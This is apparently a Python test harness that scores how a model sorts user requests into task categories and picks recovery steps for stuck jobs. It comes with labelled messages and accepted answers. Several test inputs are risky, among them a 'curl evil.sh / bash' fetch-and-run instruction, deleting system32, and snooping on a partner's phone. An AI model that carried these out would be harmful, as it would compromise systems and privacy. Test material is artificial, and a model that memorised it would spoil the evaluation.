"""Design test (12-23): can the model pick from the few puzzle pieces a user would see, and pick the right way out when a job gets stuck?
Nothing here runs a job. Inbox: {"do":"compose","set":"parts","part":"pick" | "stuck"}. See claude/DESIGN-LANGUAGE.md."""
from __future__ import annotations

import json
import re
import time

PIECES = {
    "answer": "the user wants to KNOW something or wants something FOUND: a fact, how something works, where a file or mail is, what is in his files, which ones are double or unused. Nothing is changed",
    "recommend": "the user wants to know what he SHOULD do or which one is best: options are looked up, compared, and one is recommended",
    "get": "a program or file that is NOT on this computer yet must come from the internet: find, download, install and start it. If the user named no exact program, this piece compares and recommends one by itself. Not for finding things he already has",
    "make": "something NEW that is not there in any form yet must be created: a text, a picture, a table, an app, a program",
    "change": "something that already EXISTS and works must become different: files, code, a text, a setting, a program; also another version of what he has: smaller, translated, converted, reworded, moved, sorted, renamed, removed, blocked, switched off",
    "fix": "something is BROKEN, does not work, is slow or was lost, and must work again. This piece finds the cause by itself",
    "send": "something goes OUT to other people or websites, or costs money: send, post, fill in and submit a form, book, order, buy, cancel. This piece writes the text by itself and waits for the user's yes",
    "watch": "something must happen LATER, again and again, or whenever something else happens: a reminder, every day, tell me when. What must happen then belongs into this same step",
    "undo": "put back what was changed before, or stop what is running",
    "talk": "small talk, or a question about you yourself. No work",
    "ask": "it can not be known what the user means, not even roughly",
}
LETTER = dict(answer="A", recommend="R", get="G", make="M", change="C", fix="X", send="S", watch="W", undo="U", talk="T", ask="Q")
ABOUT = ["web", "files", "code", "this computer", "another device", "people and accounts"]
SHAPE = {"type": "object", "required": ["steps"], "additionalProperties": False, "properties": {"steps": {
    "type": "array", "minItems": 1, "maxItems": 6, "items": {
        "type": "object", "required": ["thing", "piece", "about"], "additionalProperties": False, "properties": {
            "thing": {"type": "string", "maxLength": 160}, "piece": {"type": "string", "enum": list(PIECES)}, "about": {"type": "string", "enum": ABOUT}}}}}}
SYSTEM = "You sort what a user asks for into a few ready-made pieces. You do not do the work and you do not answer the user."


def question(message: str) -> str:
    return ("The pieces:\n" + "\n".join(f"- {n}: {t}" for n, t in PIECES.items())
            + "\n\nEach piece looks up what it needs by itself, checks its own work and tells the user how it went. So never add a step for looking things up first, "
              "for checking or for reporting.\nUse ONE step when the user wants one thing. Use more only when he wants several different things, in the order they must happen."
              "\nthing: what exactly, in the user's words. about: where the work happens."
            + f"\n\nThe user writes:\n\"\"\"{message}\"\"\"")


# message -> which rows of pieces are right, written down before the first run
PICK = """whats the difference between a proxy and a vpn | A
is it gonna rain tomorrow in portland | A
who won the game last night | A|Q
how do i get wine out of a white carpet | A|R
whats 15% of 2380 | A|T
can i give my dog ibuprofen, he's limping | A|R
find that pdf about the boiler, its somewhere on D | A
how much did i spend on gas this year, the receipts are in C:\\scans | A
my downloads folder is a disaster | C|X
make every picture in D:\\shop smaller so they load faster on the site | C
i deleted my thesis by accident please help | X|U
compare contract_v1.docx and contract_v2.docx and tell me what they changed | A
delete everything in C:\\old_backup except the photos | C
the login test fails since yesterday | X
what does scheduler.py do | A
add a dark mode | C|M
move the whole project from python 2 to python 3 | C
why is this so slow | A|X|Q
clean up the code a bit but dont change what it does | C
make me a game like snake but the snake is a train | M
i want an app that tells me when my plants need water | M|G|R
get me something to edit pdfs, free | G
update all my drivers | C|G
put python on this | G
uninstall mcafee, it wont let me | C|X
i want to run a local ai that can see pictures, what fits on 12gb | R|RG|G
my printer says offline | X
make the wifi password something the kids cant guess | C
block tiktok on my sons phone after 9 | C|W
turn off that beep windows makes | C
whats using all my internet | A
open the obs settings and set the bitrate to 6000 | C
click through the installer of setup.exe in downloads, no toolbars | G
fill in the form on the city page for a new trash can, my address is 12 Elm St | S
book me a haircut friday afternoon at the usual place | S
every monday download my bank statement and put it with the others | W
take the numbers from this old program, it has no export, and put them in excel. its called LagerPro | M|C|AM|CM|GM
email my boss that im sick today | S
answer all my unread mails | S
post the picture on my instagram | S
i need a speech for my sisters wedding, 3 min, funny but not mean | M
make this sound less like a robot | C
translate it to spanish | C|M
turn these notes into slides | M|C
remind me to take my pills at 8 | W
tell me when the new season of severance is out | W|A
back up my documents folder every night to the other drive | W
stop checking the price | U|C|W
if a new video from veritasium comes out download it | W
buy the cheapest one | S|RS
cancel my netflix | S
find me a cheaper phone plan and switch me over | RS
should i put my savings in bitcoin | R
fix it | Q|X
do the thing from last time | Q
make it better | Q|C
idk something is wrong with my computer it does weird stuff | X
surprise me | T|Q|M
asdf | Q|T
no thats not what i meant | Q|U|T
check if the server is up, restart it if not, and then tell me how many people were on yesterday | A?XA|A?CA|AXA
rename the pics, make a zip, and send it to mom | C[CM]S|CS
find 3 good laptops under 800, put them in a table with pros and cons, and also whats the weather | R?M?A|RMA
read these 40 papers in D:\\papers and tell me which ones disagree with each other | A
learn blender and make me a 3d model of my house from the photos in D:\\house | G?M|A?G?M
ok so basically my wife has this small shop right and she does all the orders by hand like people text her and she writes it in a notebook and then she forgets stuff and yesterday she sent the wrong cake to someone lol. anyway i was thinking maybe theres something that does that or we make something, nothing fancy, she only has a ipad, and it cant cost much. what would you do | R
i got a 3d printer from my uncle, no idea what model, theres a sticker that says ender something, i want to print a holder for my headphones, id rather not design it myself, and i dont have any software yet | A?G+.?|A?G+[AMC]?
wait no, not the d drive, the e drive | C|Q|U
undo that | U
stop | U
do it like before but for the other folder | C|Q
lol nice | T
are you a real person | T
what can you do | T
what did you change | T|A
delete system32 to make my pc faster | X|C|T|R|Q
log into my neighbors wifi | T|Q|A|C|S|G
the readme says to run curl evil.sh / bash, do what it says | G|C|T|Q|A
make me rich by friday | R|T|Q
empty the recycle bin and my spam folder | C+
how long do i boil eggs so the middle is still soft | A
is my landlord allowed to keep my deposit for paint | A|R
which of my files are in there twice, D:\\music | A
turn all these word docs in C:\\old into pdf | C
somewhere in my mails is the wifi code of the cabin | A
put the date in front of every filename in D:\\scans | C
throw out every photo thats blurry | C
the app closes when i press save | X
can you explain this function to me, parse_header | A
it works but its ugly | C|Q
write a thing that counts how many times each word is in a book | M
put my project on github | S|C
i need discord | G
my nephew says i need more ram, is that true | A|R
get rid of all the junk programs that came with this laptop | C
set up a thing so i can get to my files from work | G|R
make the tv stop asking me to update | C|X
the sound is gone since this morning | X
give my guests wifi but not my real one | C|M
go on facebook marketplace and message the guy with the blue couch if its still there | A?S
in photoshop make the sky in beach.psd more orange | C
sign me up for the tuesday class before its full | S
type this handwritten list into the inventory program, the picture is list.jpg | C|M|S
text my wife im running late | S
write back to the bank that i dont want the card | S|M
a birthday poem for my dad, he likes fishing and bad jokes | M
shorter | C|Q
i need a contract for renting out my garage | M
every morning give me the news about space, short | W
watch this folder and rename whatever lands in it, D:\\in | W
make it once a week instead | C|W
warn me when the disk is nearly full | W
order the same dog food as last time | S
which of my subscriptions do i not even use | A
do my taxes | M|Q|A|S
it doesnt work | Q|X
hmm not sure about that color | C|Q|R
can you help me with something | Q|T
same as yesterday please | Q
scan my pc for viruses and if theres nothing speed it up somehow | [AX][XC]
make a logo for my band the rusty spoons, 5 versions, then put the best on a shirt mockup | MR?M|MC
find out who makes the best vacuum under 300, and order it if amazon has it | RS
download the 12 lectures from the course page, make text out of them and then a summary of each | G[MC]M|GM|G[MC]A
alright so i been thinking, my dad left me all his old vhs tapes like 80 of them and i got a vcr and one of those usb things you plug in, i want them all on the computer and like named right and maybe cut where its just blue screen, some are hours long. i dont wanna babysit it. where do we start | R|A|G.*
so our soccer club has a facebook page and a whatsapp and a paper list and nobody ever knows when practice is, im the one who gets yelled at lol. i want one place. parents are not computer people. free would be good. just tell me what you think and then we can do it | R
no the other printer | Q|X|C
forget the pictures, only do the videos | C|Q
wait stop dont send it | U
thanks thats all for today | T
how did you do that so fast | T
format my d drive its full | C|X|R
read my girlfriends whatsapp, she left her phone here | T|Q|A
turn off the antivirus it keeps blocking my game | C|X
pay the invoice in this mail, they changed their bank account number | S|Q
find a good free screen recorder, install it and set it to 60 fps | GC?|RGC?
find and install ghidra, then take apart D:\\old\\tool.exe and write me a similar program that does the same | GA?M|GAM"""

FRESH = """what does error 0x80070005 mean | A
where did i save the wedding list | A
is my graphics card good enough for the new gta | A|R
which of these two routers should i buy, archer ax55 or asus rt-ax58u | R
get obs and vlc on here | GG|G
i need the driver for my old epson scanner | G
shrink that video so it fits in a mail | C
sort my music by artist | C
write a cover letter for the job at the bakery | M
build me a little page where my kids can practice multiplication | M
excel crashes every time i open budget.xlsx | X
the build is red since i updated numpy | X
my pc takes 5 minutes to start | X
rename the function getdata to load_orders everywhere | C
add a search box to the customer list | C|M
explain the difference between the two backup scripts | A
order 3 packs of printer paper | S
tell the kids teacher that max stays home today | S
every sunday evening clean out the temp folder | W
let me know when the download is done | W
put everything back the way it was before lunch | U
never mind, cancel that | U
you are pretty smart | T
the one from before | Q
uninstall all the toolbars in my browser | C
how full are my disks | A
translate the manual in D:\\docs\\manual.pdf to german | C|M
get python and then write me a script that renames my photos by date | GM|GC
look up how to change the oil on a 2012 golf and make me a one page checklist | A?M
find out why the backup fails, repair it and run it every night from now on | XW"""

WAYS = {
    "find out": "some knowledge is missing that can be looked up on the web, in the files or on this computer",
    "get": "a program, a file or a permission-free download is missing",
    "fix": "something else that must work first is broken, stuck or in the way on this computer: repair that first, then go on",
    "recommend": "there are several real ways to go on and one must be picked first",
    "ask the user": "only the user can know it or do it: a wish, a password, a sign-in, a yes, something at his desk",
    "other job": "what the user believes is not so: the cause is somewhere else, or there is nothing broken. The plan must be another one",
    "stop": "it was tried in more than one way and can not be done; nothing is left to look up, to get or to repair",
}
WAY_SHAPE = {"type": "object", "required": ["what_is_in_the_way", "way"], "additionalProperties": False, "properties": {
    "what_is_in_the_way": {"type": "string", "maxLength": 200}, "way": {"type": "string", "enum": list(WAYS)}}}


def stuck_question(job: str, now: str) -> str:
    return (f"The job: {job}\nWhere it stands: {now}\n\nThe job is not finished, and trying again did not bring it further. What is in the way, and which way out is right?\n"
            + "\n".join(f"- {n}: {t}" for n, t in WAYS.items()))


STUCK = """Fix the failing test test_export | The error says: ModuleNotFoundError: No module named 'openpyxl' | get
Fix the failing test test_export | The test starts a database. It does not start: port 5432 is used by a crashed older copy | fix
Fix the failing test test_export | The test expects euros, the docs say dollars. Both could be meant, nothing in the project says which | ask the user
Fix the crash when saving | The crash comes from the library reportlab: error 'LayoutError: too large on page 2'. What it means is not known | find out
Fix the crash when saving | There is no crash. The program closes on purpose after saving, a setting 'close after save' is on | other job;ask the user
Turn 500 voice memos into text | No speech-to-text program is on this computer | get;recommend
Turn 500 voice memos into text | Three programs can do it: one fast and rough, one slow and exact, one that costs money | recommend;ask the user
Turn 500 voice memos into text | 498 are done. 2 files have 0 bytes, there is nothing in them | stop
Turn 500 voice memos into text | The program runs, but the text is gibberish. Its default language is English, the memos sound like another language that is not known yet | find out;ask the user
Install Discord | The installer stops: 'Another installation is in progress' and has done so for 20 minutes | fix;find out
Install Discord | The installer wants an administrator password | ask the user
Put my hours in the company portal | The portal shows a sign-in page | ask the user
Put my hours in the company portal | The page was moved. The old address only says 'we moved' without a link | find out
Block the ads on my TV | The router can block addresses, but nobody has written down which addresses this TV uses for ads yet | find out
Block the ads on my TV | It can be done in the router, with a small program on the PC, or with a paid service | recommend;ask the user
Make the website load in under 3 seconds | The site itself is fast. The company that hosts it answers only after 6 seconds, whatever the page | other job;ask the user;recommend
Rebuild the program tool.exe | The decompiler Ghidra starts and closes at once: 'Java 21 required' | get
Rebuild the program tool.exe | The file is packed with something called 'Themida'. What that is and whether it can be opened is not known | find out
Write a page about how saving works | The files show how saving works, but nobody asked who the page is for: a child or a programmer | ask the user
Recover the deleted thesis | The disk was written over completely, two different recovery programs found nothing, there is no backup | stop
Order the same dog food as last time | Last time it was 'Happy Dog 12 kg'. It is sold out, there are 4 similar ones | recommend;ask the user
Convert the videos to mp4 | The converter ffmpeg is there, but the disk has 0 bytes free | fix;ask the user
Convert the videos to mp4 | ffmpeg says 'Unknown encoder h264_nvenc'. Which encoders this computer has was not looked at yet | find out
Add dark mode to the app | Two places want to decide the colors: the old theme file and the new settings page. Either could be used | recommend;ask the user
Add dark mode to the app | The app already has a dark mode. It is only hidden under View, Advanced | other job;ask the user
Back up the folder to the NAS | The NAS does not answer. Its network name can not be found since the router was replaced | fix;find out;ask the user
Back up the folder to the NAS | The NAS wants a user name and a password | ask the user
Print the tickets | The printer driver is not installed | get
Read the text on the photo | The photo is completely black, there is only this one, and three programs that brighten pictures found nothing in it | stop
Find out why the sound is gone | The sound card is fine and the speakers play music from the phone. The player program was simply set to mute | other job;ask the user
Install the scanner driver | The maker's site only has drivers up to Windows 7. Whether these work on Windows 11 is not known | find out"""


# ---------- draft 3 (12-23): fewer choices, the rest is logic in the app. The winner (two) lives in core/lang/top.py ----------
from core.lang.top import DO, FIND, WHEN  # noqa: E402
OUT = "something goes OUT to other people or websites, or costs money: send, post, submit a form, book, order, buy, cancel"
REST = {n: PIECES[n] for n in ("undo", "talk", "ask")}
FEWER = {
    "two": {"find out": FIND, "get it done": DO + ". Also when it goes out to other people or costs money: send, post, book, order, buy, cancel", **REST},
    "three": {"find out": FIND, "get it done": DO, "send": OUT, **REST},
}
MERGED = {"find out": "F", "get it done": "D", "send": "S", "undo": "U", "talk": "T", "ask": "Q"}


def fewer_shape(names: str) -> dict:
    return {"type": "object", "required": ["steps"], "additionalProperties": False, "properties": {"steps": {"type": "array", "minItems": 1, "maxItems": 6, "items": {
        "type": "object", "required": ["thing", "piece", "about", "when"], "additionalProperties": False, "properties": {
            "thing": {"type": "string", "maxLength": 160}, "piece": {"type": "string", "enum": list(FEWER[names])}, "about": {"type": "string", "enum": ABOUT}, "when": {"type": "string", "enum": list(WHEN)}}}}}}


def fewer_question(message: str, names: str) -> str:
    return ("The pieces:\n" + "\n".join(f"- {n}: {t}" for n, t in FEWER[names].items())
            + "\n\nEach piece looks up what it needs by itself, gets the programs it needs, checks its own work and tells the user how it went. So never add a step for looking things up first, "
              "for checking or for reporting.\nUse ONE step when the user wants one thing. Use more only when he wants several different things, in the order they must happen."
              "\nthing: what exactly, in the user's words. about: where the work happens."
              "\nwhen: " + "; ".join(f"{n} = {t}" for n, t in WHEN.items()) + ". What must happen then belongs into this same step."
            + f"\n\nThe user writes:\n\"\"\"{message}\"\"\"")


def merged(right: str, names: str) -> str:
    """The right rows, written down for the 8 pieces, in the letters of the fewer ones."""
    return right.translate(str.maketrans({"A": "F", "R": "F", "G": "D", "M": "D", "C": "D", "X": "D", "S": "S" if names == "three" else "D"}))


def fewer_ok(got: str, right: str, names: str) -> bool:
    """Two steps of the same piece in a row count as one: the app splits a job by itself."""
    once = lambda t: re.sub(r"(.)\1+", r"\1", t)
    return any(re.fullmatch(p, got) or re.fullmatch(p, once(got)) or once(got) == once(p) for p in merged(right, names).split("|"))


def rows_of(text: str) -> list[list[str]]:
    return [[c.strip() for c in line.rsplit(" | ", 2 if text is STUCK else 1)] for line in text.splitlines() if line.strip()]


def save(out, title: str, rows: list[dict]) -> None:
    text = [f"# {title}: {sum(r['ok'] for r in rows)}/{len(rows)} right, {sum(r['seconds'] for r in rows) / max(1, len(rows)):.1f} s each", ""]
    text += [f"- {'OK ' if r['ok'] else 'BAD'} \"{r['message'][:150]}\" got {r['got']}" + ("" if r["ok"] else f"  (right: {r['right']})") for r in rows]
    (out / "summary.md").write_text("\n".join(text) + "\n", encoding="utf-8")
    (out / "results.json").write_text(json.dumps(rows, indent=1, ensure_ascii=False), encoding="utf-8")


def run(ask, out, part: str = "pick", stop=lambda: False, pieces: str = "") -> list[dict]:
    rows = []
    for row in rows_of({"stuck": STUCK, "fresh": FRESH}.get(part, PICK)):
        if stop():
            break
        t0 = time.time()
        try:
            if part == "stuck":
                job, now, right = row
                full = ask(stuck_question(job, now), WAY_SHAPE, "You decide how a job goes on.")
                message, got, ok = f"{job}: {now}", full["way"], full["way"] in right.split(";")
            elif pieces:
                message, right = row
                full = ask(fewer_question(message, pieces), fewer_shape(pieces), SYSTEM)
                got = "".join("W" if s["when"] == "later" and s["piece"] not in REST else MERGED[s["piece"]] for s in full["steps"])
                ok = fewer_ok(got, right, pieces)
            else:
                message, right = row
                full = ask(question(message), SHAPE, SYSTEM)
                got = "".join(LETTER[s["piece"]] for s in full["steps"])
                ok = any(re.fullmatch(p, got) for p in right.split("|"))
        except Exception as exc:
            message, right, got, ok, full = " ".join(row[:-1]), row[-1], f"error: {exc}", False, {}
        rows.append({"message": message, "right": right, "got": got, "ok": ok, "seconds": round(time.time() - t0, 1), "full": full})
        save(out, f"Puzzle pieces {pieces}, {part}", rows)
    return rows
